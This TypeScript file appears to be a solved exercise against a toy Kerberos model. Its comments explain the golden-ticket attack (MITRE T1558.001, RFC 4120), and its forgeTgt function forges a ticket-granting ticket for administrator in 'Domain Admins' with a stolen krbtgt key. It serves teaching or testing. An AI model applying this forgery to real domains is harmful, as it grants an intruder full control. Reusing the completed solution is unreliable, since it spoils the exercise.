// The KDC cannot tell a ticket-granting ticket it issued from one somebody
// sealed in the same key: anything that opens under the krbtgt key is
// believed, whoever the ticket names. With that key an attacker mints a TGT
// for any account and any groups (the golden ticket, MITRE ATT&CK
// T1558.001: "Adversaries who have the KRBTGT account password hash may
// forge Kerberos ticket-granting tickets (TGT)"). RFC 4120 section 5.3: a
// ticket's enc-part "is encrypted in the key shared by Kerberos and the end
// server", and for a TGT that server is the ticket-granting service.
//
//	const part: TicketPart = { client, groups, sessionKey: key.toString("base64"), endTime };
//	seal(krbtgtKey, TICKET, part)
//
// TODO:
//  1. Make forgeTgt return a TGT for administrator@EXAMPLE.COM in the group
//     "Domain Admins", sealed with the stolen krbtgt key.
import { MAX_LIFETIME_MS, newKey, seal, TICKET, type TicketPart } from "../kerberos_model/kerberos.ts";

export interface Forged {
	ticket: string;
	sessionKey: Buffer;
	client: string;
}

export function forgeTgt(krbtgtKey: Buffer, now: number): Forged {
	const sessionKey = newKey();
	const client = "administrator@EXAMPLE.COM";
	const part: TicketPart = { client, groups: ["Domain Admins"], sessionKey: sessionKey.toString("base64"), endTime: now + MAX_LIFETIME_MS };
	return { ticket: seal(krbtgtKey, TICKET, part), sessionKey, client };
}
